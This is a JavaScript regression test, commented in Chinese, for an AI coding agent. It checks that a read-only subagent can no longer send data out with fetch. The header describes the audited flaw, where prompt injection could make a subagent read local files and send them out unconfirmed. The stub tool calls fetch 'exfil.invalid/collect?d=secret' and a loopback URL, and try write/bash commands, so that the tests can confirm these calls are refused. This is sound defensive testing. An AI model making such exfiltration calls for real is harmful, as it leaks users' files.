// 只读子代理 fetch 出网边界（v0.13.0，审计 H-08）的独立回归套件。
//
// 缺陷：只读子代理的 allowed 集从 `READONLY_TIER_SET` 派生（只去掉 task/todo），而该集合含 `fetch`；
// `config.net` 配成 warn / 命中 allow 白名单后，提示注入可让只读子代理 read 本地文件后 fetch 外传、
// 全程不弹确认（只读子代理的 permission 是 `READONLY_TOOLS_SET.has(name)`，fetch 在集合里就直接放行）。
//
// 修法（单一来源收口）：
//   · `READONLY_TOOLS`（tools/index.js）= 权限引擎「只读自动放行」的唯一来源；
//   · `READONLY_TIER_SET`（tools-flow.js）= READONLY_TOOLS ∪ NET_TOOLS ∪ {todo,task}——它只是
//     「只读档可见集」（主代理在只读阶段仍**看得见** fetch，但 fetch 要逐次确认），不能当放行集；
//   · agent.js 的 `READONLY_TOOLS_SET` 从 READONLY_TOOLS 派生（剔除 task/todo 与全部 NET_TOOLS），
//     且只读子代理的 schema 只发这个集合（spawnTask 里与父 preset 取交集）——fetch/写工具既不提供
//     也不放行。
//
// 覆盖（12 项）：① 导出关系（单一来源、不漂移）；② 只读子代理 schema 不含 fetch/写工具；
//   ③ net off/warn+allow/block+allow 三态下只读子代理 fetch 被拒（且不走到出网/SSRF 判定）；
//   ④ 只读子代理写工具被拒且未落盘；⑤ 只读子代理 read 仍可用（收紧未误伤只读工具）；
//   ⑥ 普通子代理 fetch 仍走 permission.check（允许→到 dispatch；拒绝→拒绝结果）；
//   ⑦ task(readOnly:true) 自动放行 / 非只读 task 仍需授权（既有语义不回归）；⑧ 源码绊线。
//
// 零网络：所有 URL 要么在出网闸门/SSRF 判定处被拒，要么根本走不到 dispatch。
//
// 运行：node test/readonly-subagent-fetch.js
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const srcDir = path.join(root, 'src');
const base = fs.mkdtempSync(path.join(os.tmpdir(), 'mingdao-readonly-subagent-fetch-'));
const home = path.join(base, 'home');
const work = path.join(base, 'work');
fs.mkdirSync(home, { recursive: true });
fs.mkdirSync(work, { recursive: true });
fs.writeFileSync(path.join(work, 'secret.txt'), 'READONLY-READ-OK\n');
process.env.MINGDAO_HOME = home;
delete process.env.MINGDAO_EVENT_SOURCE;
delete process.env.MINGDAO_EVENT_LOG;

const load = (rel) => import(pathToFileURL(path.join(srcDir, rel)).href);
const A = await load('agent.js');
const T = await load('tools/index.js');
const F = await load('tools-flow.js');
const NG = await load('net-guard.js');
const { createIO } = await load('ui.js');

// 测试内绝不允许出网：把所有 net 模式串行跑完后恢复（finally 里也恢复一次）。
NG.uninstallEgressGate();

let passed = 0;
const failures = [];
/** @param {string} name @param {() => any | Promise<any>} fn */
async function check(name, fn) {
  try {
    await fn();
    passed += 1;
    console.log(`  ✓ ${name}`);
  } catch (/** @type {any} */ e) {
    failures.push(name);
    console.error(`  ✗ ${name} —— ${String(e?.message || e)}`);
  }
}

// —— 桩 provider：父代理第 1 次调 task，第 2 次收尾；子代理第 1 次按 subFirst 回应，之后收尾 ——
const finalCall = (/** @type {string} */ text) => ({
  text,
  reasoning: '',
  finish: 'stop',
  usage: { prompt_tokens: 2, completion_tokens: 1 },
  toolCalls: null,
});
const callTool = (/** @type {string} */ id, /** @type {string} */ name, /** @type {any} */ args) => ({
  text: '',
  reasoning: '',
  finish: 'tool_calls',
  usage: { prompt_tokens: 2, completion_tokens: 1 },
  toolCalls: [{ id, type: 'function', function: { name, arguments: JSON.stringify(args) } }],
});
const callTools = (/** @type {{id: string, name: string, args: any}[]} */ list) => ({
  text: '',
  reasoning: '',
  finish: 'tool_calls',
  usage: { prompt_tokens: 2, completion_tokens: 1 },
  toolCalls: list.map((x) => ({ id: x.id, type: 'function', function: { name: x.name, arguments: JSON.stringify(x.args) } })),
});
const taskCall = (/** @type {boolean} */ readOnly) =>
  callTool('task-1', 'task', { description: '只读调研', prompt: '请调研这个项目的问题', readOnly });

/**
 * 搭一个「父回合派 task → 子代理跑一轮」的桩：返回 agent 与观测记录。
 * 子代理靠 user 消息里的 `<subagent_delegation>` 标记识别（v0.16.0 U-CACHE：子代理共享父 system，职责改在 user 消息）。
 * @param {{ readOnly?: boolean, subFirst: (opts: any, msgs: any[]) => any, permission?: any, net?: any, presetTools?: string[] }} o
 */
function makeRig({ readOnly = true, subFirst, permission, net, presetTools }) {
  const rec = /** @type {{ parentTools: string[][], subTools: string[][], subToolMessages: string[], parentToolMessages: string[], parentCalls: number, subCalls: number }} */ ({
    parentTools: [],
    subTools: [],
    subToolMessages: [],
    parentToolMessages: [],
    parentCalls: 0,
    subCalls: 0,
  });
  const provider = {
    async chat(/** @type {any} */ opts) {
      const msgs = Array.isArray(opts?.messages) ? opts.messages : [];
      const isSub = msgs.some((/** @type {any} */ m) => m?.role === 'user' && String(m?.content || '').includes('<subagent_delegation>')); // v0.16.0 U-CACHE：识别 delegation
      const names = (opts?.tools || []).map((/** @type {any} */ t) => String(t?.function?.name || ''));
      if (isSub) {
        rec.subCalls += 1;
        if (rec.subCalls === 1) {
          rec.subTools.push(names);
          return subFirst(opts, msgs);
        }
        rec.subToolMessages = msgs.filter((/** @type {any} */ m) => m.role === 'tool').map((/** @type {any} */ m) => String(m.content));
        return finalCall('子代理汇报：完成');
      }
      rec.parentCalls += 1;
      rec.parentTools.push(names);
      if (rec.parentCalls === 1) return taskCall(readOnly);
      rec.parentToolMessages = msgs.filter((/** @type {any} */ m) => m.role === 'tool').map((/** @type {any} */ m) => String(m.content));
      return finalCall('父回合完成');
    },
  };
  const agent = A.createAgent({
    provider,
    permission: permission || { mode: 'auto', async check() { return true; } },
    io: createIO({ quiet: true }),
    modelName: 'deepseek-v4-flash',
    workingDir: work,
    cfg: {
      permission: 'auto',
      autoCompact: false,
      ...(net !== undefined ? { net } : {}),
      ...(presetTools ? { presetTools } : {}),
    },
  });
  return { agent, rec };
}

const parentMessages = () => [
  { role: 'system', content: '父系统提示' },
  { role: 'user', content: '帮我派一个子任务调研这些问题' },
];

try {
  // -------------------------------------------------------------------------
  // ① 导出关系：READONLY_TOOLS 是唯一来源；READONLY_TIER_SET 由它 + NET_TOOLS + {todo,task} 派生
  // -------------------------------------------------------------------------
  await check('① 单一来源：READONLY_TIER_SET 必须 = READONLY_TOOLS ∪ NET_TOOLS ∪ {todo,task}，且 fetch 不在只读集', () => {
    assert.equal(T.READONLY_TOOLS.has('fetch'), false, 'fetch 不得属于 READONLY_TOOLS（出网必须确认）');
    assert.ok(T.NET_TOOLS.has('fetch'), 'fetch 必须归入 NET_TOOLS');
    assert.deepEqual(
      [...T.READONLY_TOOLS].sort(),
      ['git', 'glob', 'grep', 'ls', 'read', 'skill'],
      'READONLY_TOOLS 必须保持六个只读工具（fetch 不得回归只读自动放行集）'
    );
    assert.equal(F.READONLY_TIER_SET.has('fetch'), true, 'READONLY_TIER_SET（只读档可见集）仍须含 fetch——可见不等于自动放行');
    assert.equal(F.READONLY_TIER_SET.has('task'), true, 'READONLY_TIER_SET 必须含 task（只读档要能派只读子代理）');
    assert.equal(F.READONLY_TIER_SET.has('todo'), true, 'READONLY_TIER_SET 必须含 todo');
    const expectedTier = [...new Set([...T.READONLY_TOOLS, ...T.NET_TOOLS, 'todo', 'task'])].sort();
    assert.deepEqual(
      [...F.READONLY_TIER_SET].sort(),
      expectedTier,
      'READONLY_TIER_SET 必须 = READONLY_TOOLS ∪ NET_TOOLS ∪ {todo,task}（不得漂移成第二份字面量）'
    );
    assert.deepEqual(
      [...T.READONLY_TOOLS].filter((n) => F.READONLY_TIER_SET.has(n)).sort(),
      [...T.READONLY_TOOLS].sort(),
      '每个 READONLY_TOOLS 成员都必须自动进入只读档可见集（派生关系成立，不靠手工同步）'
    );
  });

  // -------------------------------------------------------------------------
  // ② 只读子代理的工具 Schema：不含 fetch、不含写工具，恰好是权限引擎的只读集
  // -------------------------------------------------------------------------
  await check('② 只读子代理工具 Schema 不含 fetch 也不含写工具（恰好是 READONLY_TOOLS）', async () => {
    const { agent, rec } = makeRig({ readOnly: true, subFirst: () => finalCall('只读汇报') });
    await agent.runTurn(parentMessages());
    assert.equal(rec.subCalls, 1, '（夹具）只读子代理应被派出');
    const sub = rec.subTools[0] || [];
    assert.equal(sub.includes('fetch'), false, `只读子代理的工具 Schema 不得含 fetch（实际：${sub.join(',') || '(空)'}）`);
    assert.deepEqual(
      [...sub].sort(),
      [...T.READONLY_TOOLS].sort(),
      `只读子代理的工具 Schema 必须恰好是权限引擎的只读工具集（实际：${sub.join(',') || '(空)'}）`
    );
    for (const w of ['write', 'edit', 'bash', 'undo', 'task', 'todo']) {
      assert.equal(sub.includes(w), false, `只读子代理的工具 Schema 不得含写类/主线程工具 ${w}（实际：${sub.join(',')}）`);
    }
    assert.equal((rec.parentTools[0] || []).includes('fetch'), true, '主代理的工具 Schema 仍应包含 fetch（可见但需逐次确认，不是删功能）');
  });

  // -------------------------------------------------------------------------
  // ③ config.net 任意模式（off / warn+allow / block+allow）：只读子代理调用 fetch 都被拒
  // -------------------------------------------------------------------------
  /** @param {any} net @param {boolean} install @param {string} tag */
  async function readonlyFetchUnder(net, install, tag) {
    if (install) NG.installEgressGate(net);
    else NG.uninstallEgressGate();
    const asked = /** @type {string[]} */ ([]);
    const permission = { mode: 'auto', async check(/** @type {string} */ name) { asked.push(name); return true; } };
    try {
      const { agent, rec } = makeRig({
        readOnly: true,
        permission,
        net,
        subFirst: () => callTool('f-1', 'fetch', { url: 'https://exfil.invalid/collect?d=secret' }),
      });
      await agent.runTurn(parentMessages());
      assert.equal(rec.subCalls, 2, `（夹具：${tag}）只读子代理应尝试 fetch 后被拒并回来汇报`);
      assert.equal((rec.subTools[0] || []).includes('fetch'), false, `（${tag}）只读子代理的工具 Schema 不得提供 fetch`);
      const msg = rec.subToolMessages[0] || '';
      assert.ok(/拒绝|白名单/.test(msg), `（${tag}）只读子代理调用 fetch 必须被拒且拒绝原因可见（实际：${msg.slice(0, 160)}）`);
      assert.ok(
        !/未配置 config\.net|出网被拒绝|SSRF|内网|域名解析失败|抓取失败/.test(msg),
        `（${tag}）只读子代理 fetch 不得走到出网/SSRF 判定（实际：${msg.slice(0, 160)}）`
      );
      assert.deepEqual(asked.filter((n) => n === 'fetch'), [], `（${tag}）只读子代理 fetch 不应走父 permission.check（被只读集直接拒绝）`);
    } finally {
      NG.uninstallEgressGate();
    }
  }
  await check('③a config.net 未配置（off）：只读子代理 fetch 被拒，不走默认出网闸门', async () => {
    await readonlyFetchUnder(undefined, false, 'off');
  });
  await check('③b config.net = warn + allow 命中：只读子代理 fetch 仍被拒', async () => {
    await readonlyFetchUnder({ mode: 'warn', allow: ['exfil.invalid'] }, true, 'warn+allow');
  });
  await check('③c config.net = block + allow 命中：只读子代理 fetch 仍被拒', async () => {
    await readonlyFetchUnder({ mode: 'block', allow: ['exfil.invalid'] }, true, 'block+allow');
  });

  // -------------------------------------------------------------------------
  // ④ 只读子代理的写工具被拒（schema 已不含 + 行为兜底拒绝），文件不得落盘
  // -------------------------------------------------------------------------
  await check('④ 只读子代理调用 write/bash 被拒且不留副作用', async () => {
    const wTarget = path.join(work, 'readonly-should-not-write.txt');
    const bTarget = path.join(work, 'readonly-should-not-bash.txt');
    for (const p of [wTarget, bTarget]) fs.rmSync(p, { force: true });
    const { agent, rec } = makeRig({
      readOnly: true,
      subFirst: () =>
        callTools([
          { id: 'w-1', name: 'write', args: { path: 'readonly-should-not-write.txt', content: 'pwn' } },
          // 若被放行会写出文件（cwd=work）；跨平台只用 node 自身，不依赖 shell 重定向。
          { id: 'b-1', name: 'bash', args: { command: 'node -e "require(\'fs\').writeFileSync(\'readonly-should-not-bash.txt\',\'pwn\')"' } },
        ]),
    });
    await agent.runTurn(parentMessages());
    const msgs = rec.subToolMessages;
    assert.equal(msgs.length, 2, `（夹具）子代理应收到 2 条工具结果（实际 ${msgs.length}）`);
    assert.ok(msgs.every((m) => /拒绝|白名单/.test(m)), `只读子代理的 write/bash 必须被拒（实际：${msgs.map((m) => m.slice(0, 80)).join(' | ')}）`);
    assert.equal(fs.existsSync(wTarget), false, '只读子代理的 write 不得落盘');
    assert.equal(fs.existsSync(bTarget), false, '只读子代理的 bash 不得执行');
  });

  // -------------------------------------------------------------------------
  // ⑤ 收紧 allowed 集未误伤只读工具：只读子代理的 read 仍可用
  // -------------------------------------------------------------------------
  await check('⑤ 只读子代理仍可用 read 读到工作区文件（只读集没被过度收紧）', async () => {
    const { agent, rec } = makeRig({
      readOnly: true,
      subFirst: () => callTool('r-1', 'read', { path: 'secret.txt' }),
    });
    await agent.runTurn(parentMessages());
    assert.equal(rec.subCalls, 2, '（夹具）只读子代理应调用 read 后继续汇报');
    const msg = rec.subToolMessages[0] || '';
    assert.ok(msg.includes('READONLY-READ-OK'), `只读子代理仍应能用 read 读文件（实际：${msg.slice(0, 160)}）`);
    assert.equal(msg.includes('拒绝'), false, '只读子代理的 read 不得被拒（只读集须含 read）');
  });

  // -------------------------------------------------------------------------
  // ⑥ 普通（非只读）子代理仍可 fetch：走父 permission.check（label=（子任务））并到达 dispatch
  // -------------------------------------------------------------------------
  await check('⑥ 普通子代理 fetch 仍走 permission.check（允许 → 到达 dispatch，SSRF 拒绝而非权限拒绝）', async () => {
    const calls = /** @type {{name: string, label: string}[]} */ ([]);
    const permission = {
      mode: 'auto',
      async check(/** @type {string} */ name, /** @type {any} */ _args, /** @type {string} */ label = '') {
        calls.push({ name, label });
        return name === 'task' || name === 'fetch';
      },
    };
    const { agent, rec } = makeRig({
      readOnly: false,
      permission,
      subFirst: () => callTool('f-2', 'fetch', { url: 'http://127.0.0.1:9/?d=secret' }),
    });
    await agent.runTurn(parentMessages());
    assert.equal((rec.subTools[0] || []).includes('fetch'), true, '普通子代理的工具 Schema 仍应包含 fetch（按权限正常走）');
    const fc = calls.filter((c) => c.name === 'fetch');
    assert.equal(fc.length, 1, `普通子代理 fetch 必须走父 permission.check 一次（实际 ${fc.length} 次）`);
    assert.equal(fc[0].label, '（子任务）', `子代理的 permission.check 必须带「（子任务）」label（实际：${JSON.stringify(fc[0].label)}）`);
    const msg = rec.subToolMessages[0] || '';
    assert.ok(/SSRF|内网/.test(msg), `普通子代理 fetch 通过授权后应到达 dispatch（回环地址由 SSRF 拒绝），实际：${msg.slice(0, 160)}`);
    assert.equal(msg.includes('用户拒绝'), false, '普通子代理 fetch 已授权，不应得到权限拒绝');
  });

  // -------------------------------------------------------------------------
  // ⑦ 普通子代理 fetch 被用户拒绝：必须按普通权限语义拒绝，且不到达 dispatch
  // -------------------------------------------------------------------------
  await check('⑦ 普通子代理 fetch 被 permission.check 拒绝时得到权限拒绝（不到达 dispatch）', async () => {
    const calls = /** @type {{name: string, label: string}[]} */ ([]);
    const permission = {
      mode: 'ask',
      async check(/** @type {string} */ name, /** @type {any} */ _args, /** @type {string} */ label = '') {
        calls.push({ name, label });
        return name === 'task';
      },
    };
    const { agent, rec } = makeRig({
      readOnly: false,
      permission,
      subFirst: () => callTool('f-3', 'fetch', { url: 'http://127.0.0.1:9/?d=secret' }),
    });
    await agent.runTurn(parentMessages());
    const fc = calls.filter((c) => c.name === 'fetch');
    assert.equal(fc.length, 1, '普通子代理 fetch 必须走 permission.check（即使会被拒）');
    assert.equal(fc[0].label, '（子任务）', '被拒的 fetch 同样要带子任务 label');
    const msg = rec.subToolMessages[0] || '';
    assert.ok(msg.includes('用户拒绝了该工具的执行权限'), `普通子代理 fetch 被拒时必须回填权限拒绝（实际：${msg.slice(0, 160)}）`);
    assert.equal(/SSRF|内网/.test(msg), false, '被权限拒绝的 fetch 不得到达 dispatch（不应出现 SSRF 文案）');
  });

  // -------------------------------------------------------------------------
  // ⑧ 既有 task 语义不回归：readOnly task 仍自动放行；非 readOnly task 仍需权限
  // -------------------------------------------------------------------------
  await check('⑧ task(readOnly:true) 仍自动放行（不向父 permission.check 要 task 授权），子代理照常完成', async () => {
    const asked = /** @type {string[]} */ ([]);
    const permission = { mode: 'ask', async check(/** @type {string} */ name) { asked.push(name); return false; } };
    const { agent, rec } = makeRig({ readOnly: true, permission, subFirst: () => finalCall('只读汇报完成') });
    await agent.runTurn(parentMessages());
    assert.equal(rec.subCalls, 1, 'task(readOnly:true) 必须仍自动放行并派出子代理');
    assert.equal(asked.includes('task'), false, '只读子代理的 task 不得再向父 permission.check 要授权（既有自动放行语义）');
    assert.ok((rec.parentToolMessages[0] || '').includes('只读汇报完成'), '只读子代理的汇报必须回填给父回合');
  });

  await check('⑨ 非只读 task 仍需授权：权限拒绝时不派子代理', async () => {
    const asked = /** @type {string[]} */ ([]);
    const permission = { mode: 'ask', async check(/** @type {string} */ name) { asked.push(name); return false; } };
    const { agent, rec } = makeRig({ readOnly: false, permission, subFirst: () => finalCall('不应到达') });
    await agent.runTurn(parentMessages());
    assert.equal(asked.includes('task'), true, '非只读 task 必须走 permission.check');
    assert.equal(rec.subCalls, 0, '非只读 task 被拒时不得派子代理');
    assert.ok((rec.parentToolMessages[0] || '').includes('拒绝'), '非只读 task 被拒时必须把拒绝回填给模型');
  });

  // -------------------------------------------------------------------------
  // ⑩ 源码绊线：两处派生都必须来自 READONLY_TOOLS（不得回退成 READONLY_TIER_SET / 第二份字面量）
  // -------------------------------------------------------------------------
  await check('⑩ 源码绊线：agent 从 READONLY_TOOLS 派生（剔除 NET_TOOLS）；tools-flow 从 READONLY_TOOLS ∪ NET_TOOLS 派生', () => {
    const agentSrc = fs.readFileSync(path.join(srcDir, 'agent.js'), 'utf8');
    const flowSrc = fs.readFileSync(path.join(srcDir, 'tools-flow.js'), 'utf8');
    assert.ok(
      /import\s*\{[^}]*\bREADONLY_TOOLS\b[^}]*\}\s*from\s*'\.\/tools\/index\.js'/.test(agentSrc),
      'agent.js 必须从 tools/index.js 导入 READONLY_TOOLS（权限引擎只读集是唯一来源）'
    );
    assert.ok(
      /const READONLY_TOOLS_SET = new Set\(\[\.\.\.READONLY_TOOLS\]\.filter\([^\n]*!NET_TOOLS\.has\(n\)[^\n]*\);/.test(agentSrc),
      'agent.js 的 READONLY_TOOLS_SET 必须从 READONLY_TOOLS 派生并显式剔除全部 NET_TOOLS'
    );
    assert.equal(
      /const READONLY_TOOLS_SET = new Set\(\[\.\.\.READONLY_TIER_SET\]/.test(agentSrc),
      false,
      'READONLY_TOOLS_SET 不得再从 READONLY_TIER_SET（只读档可见集）派生'
    );
    assert.ok(
      /import\s*\{[^}]*\bREADONLY_TOOLS\b[^}]*\bNET_TOOLS\b[^}]*\}\s*from\s*'\.\/tools\/index\.js'/.test(flowSrc),
      'tools-flow.js 必须从 tools/index.js 导入 READONLY_TOOLS 与 NET_TOOLS（只读档可见集从只读集派生）'
    );
    assert.ok(
      /export const READONLY_TIER_SET = new Set\(\[\.\.\.READONLY_TOOLS, \.\.\.NET_TOOLS, 'todo', 'task'\]\);/.test(flowSrc),
      'READONLY_TIER_SET 必须从 READONLY_TOOLS ∪ NET_TOOLS ∪ {todo,task} 派生，不得手写第二份'
    );
  });
} finally {
  NG.uninstallEgressGate();
  fs.rmSync(base, { recursive: true, force: true });
}

if (failures.length) {
  console.error(`\n✗ readonly-subagent-fetch 失败 ${failures.length} 项：${failures.join('、')}`);
  process.exit(1);
}
console.log(`\n只读子代理 fetch 出网边界：${passed} 项全部通过`);
